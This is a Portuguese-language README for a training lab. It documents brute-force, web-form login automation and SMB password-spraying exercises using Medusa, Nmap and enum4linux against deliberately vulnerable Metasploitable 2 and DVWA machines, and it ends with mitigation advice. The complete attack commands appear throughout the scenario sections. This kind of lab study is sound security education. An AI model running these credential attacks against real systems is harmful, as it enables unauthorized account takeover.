# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático do **Bootcamp/Desafio DIO** — simulação de ataques de força
bruta contra serviços FTP, um formulário web (DVWA) e SMB, usando **Kali
Linux** e a ferramenta **Medusa**, em um laboratório controlado com
**Metasploitable 2** e **DVWA**.

> ⚠️ **Aviso legal e ético**
> Todos os testes deste repositório foram executados **exclusivamente em um
> laboratório isolado (rede host-only, sem acesso à internet ou a redes de
> terceiros)**, contra máquinas virtuais criadas propositalmente vulneráveis
> (Metasploitable 2 e DVWA). Nunca utilize as técnicas aqui descritas contra
> sistemas, redes ou aplicações sem **autorização explícita e por escrito**
> do proprietário. Isso é crime previsto na Lei 12.737/2012 (Lei Carolina
> Dieckmann) e no Marco Civil da Internet.

---

## Índice

- [Objetivos de aprendizagem](#objetivos-de-aprendizagem)
- [Arquitetura do laboratório](#arquitetura-do-laboratório)
- [1. Configuração do ambiente](#1-configuração-do-ambiente)
- [2. Reconhecimento](#2-reconhecimento)
- [3. Cenário 1 — Força bruta em FTP](#3-cenário-1--força-bruta-em-ftp)
- [4. Cenário 2 — Automação de login no DVWA](#4-cenário-2--automação-de-login-no-dvwa)
- [5. Cenário 3 — Enumeração + Password Spraying em SMB](#5-cenário-3--enumeração--password-spraying-em-smb)
- [6. Validação dos acessos obtidos](#6-validação-dos-acessos-obtidos)
- [7. Recomendações de mitigação](#7-recomendações-de-mitigação)
- [Estrutura do repositório](#estrutura-do-repositório)
- [Referências](#referências)

---

## Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o GitHub como portfólio técnico de segurança ofensiva/defensiva.

## Arquitetura do laboratório

```
 ┌───────────────────────┐        rede interna (host-only)        ┌───────────────────────────┐
 │       Kali Linux       │  ───────────────────────────────────▶ │       Metasploitable 2      │
 │   (máquina de ataque)  │        ex: 192.168.56.0/24             │  (alvo FTP / SMB / DVWA)     │
 │   IP: 192.168.56.10x   │ ◀───────────────────────────────────  │   IP: 192.168.56.10x         │
 └───────────────────────┘                                        └───────────────────────────┘
```

Duas VMs no **VirtualBox**, conectadas por um **adaptador host-only**, sem
saída para a internet nem para a rede do host — o laboratório fica
totalmente isolado.

## 1. Configuração do ambiente

### 1.1. Máquinas virtuais

| VM | Função | Download |
|---|---|---|
| Kali Linux | Máquina de ataque | https://www.kali.org/get-kali/ |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, serviços diversos) | https://sourceforge.net/projects/metasploitable/ |
| DVWA | Aplicação web vulnerável (pode rodar dentro do próprio Metasploitable2/XAMPP ou em outra VM Linux com Apache+PHP+MySQL) | https://github.com/digininja/DVWA |

### 1.2. Rede host-only no VirtualBox

1. Em **Arquivo > Preferências de Rede do Host**, crie (ou use) um adaptador
   `VirtualBox Host-Only Network` (ex: `vboxnet0`, sub-rede `192.168.56.0/24`).
2. Em cada VM (Kali e Metasploitable2): **Configurações > Rede > Adaptador 1
   > Conectado a: Rede exclusiva do hospedeiro (Host-only)**, selecionando
   esse mesmo adaptador.
3. Ligue as duas VMs e confira o IP de cada uma:
   - Metasploitable2: login `msfadmin` / senha `msfadmin`, depois `ifconfig`.
   - Kali: `ip a`.
4. Confirme que o Kali enxerga o Metasploitable2:
   ```bash
   ping -c 3 <IP_do_Metasploitable2>
   ```

### 1.3. Instalação das ferramentas no Kali

A maioria já vem instalada por padrão no Kali. Caso falte alguma:

```bash
sudo apt update
sudo apt install -y medusa nmap smbclient enum4linux hydra
```

### 1.4. Subindo o DVWA

Se o DVWA ainda não estiver rodando dentro do Metasploitable2, a forma mais
simples é clonar o projeto em uma VM Linux com Apache/PHP/MySQL (ou usar a
imagem oficial `vulnerables/web-dvwa` via Docker, se disponível):

```bash
git clone https://github.com/digininja/DVWA.git
# configurar config/config.inc.php com as credenciais do MySQL
# acessar http://<IP_DVWA>/setup.php e clicar em "Create / Reset Database"
```

Após o setup inicial:

1. Login padrão: `admin` / `password`.
2. No menu **DVWA Security**, selecione o nível **Low** (necessário para o
   cenário de brute force sem proteção de token).

---

## 2. Reconhecimento

Com as duas VMs no ar, mapeie os serviços expostos pelo alvo:

```bash
./scripts/01_recon_nmap.sh
```

Saída esperada (resumo) no Metasploitable2:

```
21/tcp   open  ftp     vsftpd 2.3.4
22/tcp   open  ssh
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
80/tcp   open  http
```

---

## 3. Cenário 1 — Força bruta em FTP

**Serviço:** `vsftpd 2.3.4` (porta 21) no Metasploitable2.

```bash
cd scripts
./02_ftp_bruteforce.sh 192.168.56.101
```

O script executa, essencialmente:

```bash
medusa -h 192.168.56.101 \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M ftp \
       -t 4 -f \
       -O resultado_ftp_192.168.56.101.txt
```

| Parâmetro | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | wordlists de usuários e senhas |
| `-M ftp` | módulo de protocolo (FTP) |
| `-t 4` | 4 tentativas simultâneas |
| `-f` | para no primeiro par usuário/senha válido |
| `-O` | salva o log de resultado (evidência) |

**Resultado obtido no laboratório:** credencial válida `msfadmin:msfadmin`
(usuário padrão de instalação do Metasploitable2, nunca alterado).
Evidência em [`images/`](images) e no arquivo `resultado_ftp_*.txt` gerado.

---

## 4. Cenário 2 — Automação de login no DVWA

**Alvo:** módulo **Brute Force** do DVWA (`/vulnerabilities/brute/`), nível
de segurança **Low** — esse módulo foi criado propositalmente para esse
tipo de teste e aceita usuário/senha via `GET`, sem proteção de token CSRF
nesse nível.

1. Faça login manualmente no DVWA pelo navegador e copie o cookie
   `PHPSESSID` (F12 → Aplicativo/Armazenamento → Cookies).
2. Execute:

```bash
cd scripts
./03_dvwa_bruteforce.sh 192.168.56.102 <PHPSESSID_copiado>
```

Comando equivalente, explicado:

```bash
medusa -h 192.168.56.102 \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect" \
       -m FORM-METHOD:GET \
       -m COOKIE:"PHPSESSID=<valor>; security=low" \
       -t 4 \
       -O resultado_dvwa_192.168.56.102.txt
```

- `FORM:` define a URL, os parâmetros enviados (`^USER^`/`^PASS^` são
  substituídos pelas wordlists) e a **string de falha** (`F=`) usada pelo
  Medusa para identificar tentativa incorreta.
- `COOKIE:` mantém a sessão autenticada e o nível de segurança `low`.

> Caso o módulo `web-form` não esteja disponível na sua build do Medusa, o
> script também documenta o comando equivalente com **Hydra**
> (`http-get-form`), igualmente válido para este cenário.

**Resultado obtido no laboratório:** credencial válida `admin:password`.

---

## 5. Cenário 3 — Enumeração + Password Spraying em SMB

**Serviço:** Samba (portas 139/445) no Metasploitable2.

### 5.1. Enumeração de usuários (sem autenticação)

```bash
cd scripts
./04_smb_enum.sh 192.168.56.101
```

Isso lista compartilhamentos via sessão nula (`smbclient -L // -N`) e roda o
`enum4linux -a`, que — por falha de configuração do Samba (`restrict
anonymous = 0`) — revela usuários locais do sistema (ex: `msfadmin`, `user`,
`postgres`, `service`, `klog`, `sys`), que foram incorporados à wordlist
[`wordlists/usuarios.txt`](wordlists/usuarios.txt).

### 5.2. Password spraying

Em vez de testar várias senhas por usuário (o que pode travar contas em
ambientes reais), o **password spraying** testa **uma senha comum** contra
**todos os usuários** enumerados — técnica mais realista e mais furtiva:

```bash
./05_smb_password_spray.sh 192.168.56.101 msfadmin
```

```bash
medusa -h 192.168.56.101 \
       -U ../wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 \
       -O resultado_smb_spray_192.168.56.101.txt
```

**Resultado obtido no laboratório:** credencial válida `msfadmin:msfadmin`
reconfirmada via SMB — mesma senha fraca reaproveitada em múltiplos serviços,
um padrão de risco muito comum em ambientes reais.

---

## 6. Validação dos acessos obtidos

Após o Medusa reportar uma credencial válida, sempre valide manualmente:

```bash
# FTP
ftp 192.168.56.101
# (usuário/senha encontrados)

# SMB
smbclient //192.168.56.101/tmp -U msfadmin
```

Para o DVWA, basta observar a mensagem de sucesso ("Welcome to the password
protected area <usuário>") na própria saída HTTP capturada pelo Medusa/Hydra.

---

## 7. Recomendações de mitigação

| Vulnerabilidade observada | Recomendação |
|---|---|
| Credenciais padrão não alteradas (`msfadmin:msfadmin`) | Trocar todas as credenciais padrão imediatamente após o provisionamento de qualquer serviço |
| Ausência de limite de tentativas (FTP, SMB, formulário web) | Implementar *rate limiting* e bloqueio temporário de conta após N tentativas falhas |
| Sessão nula (null session) habilitada no Samba | Configurar `restrict anonymous = 2` e desabilitar enumeração anônima de usuários/compartilhamentos |
| Senhas fracas e reutilizadas entre serviços | Política de senha forte + MFA + proibição de reuso de senha entre sistemas |
| Ausência de CAPTCHA/MFA no login web | Adicionar CAPTCHA, MFA e atraso progressivo (*exponential backoff*) após tentativas falhas |
| Falta de monitoramento/alerta | Centralizar logs (SIEM) e alertar sobre múltiplas tentativas de autenticação falhas vindas do mesmo IP |
| Serviços desnecessários expostos (FTP, Telnet, SMB legado) | Desativar serviços não utilizados e segmentar a rede (firewall, VLANs) |

---

## Estrutura do repositório

```
dio-medusa-bruteforce/
├── README.md                     # este documento
├── wordlists/
│   ├── usuarios.txt               # usuários testados/enumerados
│   └── senhas.txt                 # senhas comuns/padrão testadas
├── scripts/
│   ├── 01_recon_nmap.sh            # reconhecimento inicial (Nmap)
│   ├── 02_ftp_bruteforce.sh        # Cenário 1 - FTP
│   ├── 03_dvwa_bruteforce.sh       # Cenário 2 - formulário web DVWA
│   ├── 04_smb_enum.sh              # Cenário 3 - enumeração SMB
│   └── 05_smb_password_spray.sh    # Cenário 3 - password spraying SMB
└── images/                         # capturas de tela das evidências (opcional)
```

## Referências

- [Medusa — Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux — Site oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Metasploitable 2](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual oficial](https://nmap.org/book/)
- [OWASP — Credential Stuffing & Brute Force Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)

---

*Projeto desenvolvido como parte do desafio de projeto da [DIO](https://www.dio.me/) — "Explorando Ataques de Força Bruta com Kali Linux e Medusa".*
